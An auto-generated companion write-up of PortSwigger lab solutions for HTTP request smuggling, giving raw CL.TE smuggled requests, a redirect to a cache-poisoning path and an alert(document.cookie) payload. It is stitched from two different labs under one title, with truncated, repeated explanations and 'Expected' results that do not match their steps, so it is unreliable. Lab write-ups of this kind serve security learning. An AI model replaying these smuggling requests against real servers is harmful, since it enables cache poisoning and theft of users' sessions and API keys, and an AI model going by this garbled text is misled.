# Exploiting HTTP request smuggling to perform web cache poisoning

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A49B6A52D0BBB0D0`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-16/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-16/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting HTTP request smuggling to perform web cache poisoning! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting HTTP request smuggling to perform web cache poisoning! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting HTTP request smuggling to perform web cache poisoning and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, file

## Phases

### exploitation: Exploitation

Home page: In here, we can test for HTTP request smuggling. First, we need to determine which headers are the web application is using. For example, CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header). CL.TE: Attack request: Normal request: As you can see, our normal request's response returns a 404 status code, which means the web application is vulnerable to CL.TE HTTP reque

Documented artifact:
POST / HTTP/1.1
Host: 0adc005a0496944fc115647b0019000a.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404pls HTTP/1.1
X-Foo: x

**Expected:** returns a 404 status code, which means the web application is vulnerable to CL.

### exploitation: Exploitation (command 2)

Home page: In here, we can test for HTTP request smuggling. First, we need to determine which headers are the web application is using. For example, CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header). CL.TE: Attack request: Normal request: As you can see, our normal request's response returns a 404 status code, which means the web application is vulnerable to CL.TE HTTP reque

Documented artifact:
POST / HTTP/1.1
Host: 0adc005a0496944fc115647b0019000a.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 138
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: test.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 25

smuggled=yes

**Expected:** returns a 404 status code, which means the web application is vulnerable to CL.

### exploitation: Exploitation (command 3)

Home page: In here, we can test for HTTP request smuggling. First, we need to determine which headers are the web application is using. For example, CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header). CL.TE: Attack request: Normal request: As you can see, our normal request's response returns a 404 status code, which means the web application is vulnerable to CL.TE HTTP reque

```js
alert(document.cookie);
```

**Expected:** returns a 404 status code, which means the web application is vulnerable to CL.

### exploitation: Exploitation

Home page: In here, we can try to identify the web application is vulnerable to HTTP request smuggling. First, we need to determine which type of HTTP request smuggling. Like CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header). CL.TE: Attack request: Normal request: As you can see, our normal request's response returns a 404 status code, which means the web application is vuln

Documented artifact:
POST / HTTP/1.1
Host: 0a7b0027039cfac0c0ef869700c10027.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404pls HTTP/1.1
X-Foo: x

**Expected:** GET /resources/images/blog.svg HTTP/1.1
Host: 0a7b0027039cfac0c0ef869700c10027.web-security-academy.net

HTTP/1.1 200 Ok
[...]
Your API Key is: [...]
[...]

### exploitation: Exploitation (command 2)

Home page: In here, we can try to identify the web application is vulnerable to HTTP request smuggling. First, we need to determine which type of HTTP request smuggling. Like CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header). CL.TE: Attack request: Normal request: As you can see, our normal request's response returns a 404 status code, which means the web application is vuln

Documented artifact:
POST / HTTP/1.1
Host: 0a7b0027039cfac0c0ef869700c10027.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 39
Transfer-Encoding: chunked

0

GET /my-account HTTP/1.1
X-Foo: x

**Expected:** GET /resources/images/blog.svg HTTP/1.1
Host: 0a7b0027039cfac0c0ef869700c10027.web-security-academy.net

HTTP/1.1 200 Ok
[...]
Your API Key is: [...]
[...]

### exploitation: Exploitation (command 3)

Home page: In here, we can try to identify the web application is vulnerable to HTTP request smuggling. First, we need to determine which type of HTTP request smuggling. Like CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header). CL.TE: Attack request: Normal request: As you can see, our normal request's response returns a 404 status code, which means the web application is vuln

Documented artifact:
GET /my-account HTTP/1.1
X-Foo: xGET /resources/images/blog.svg HTTP/1.1
Host: 0a7b0027039cfac0c0ef869700c10027.web-security-academy.net
Cookie: sessionId=q1jn30m6mqa7nbwsa0bhmbr7ln2vmh7z

**Expected:** GET /resources/images/blog.svg HTTP/1.1
Host: 0a7b0027039cfac0c0ef869700c10027.web-security-academy.net

HTTP/1.1 200 Ok
[...]
Your API Key is: [...]
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-16/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-16/README.md
- Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-17/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
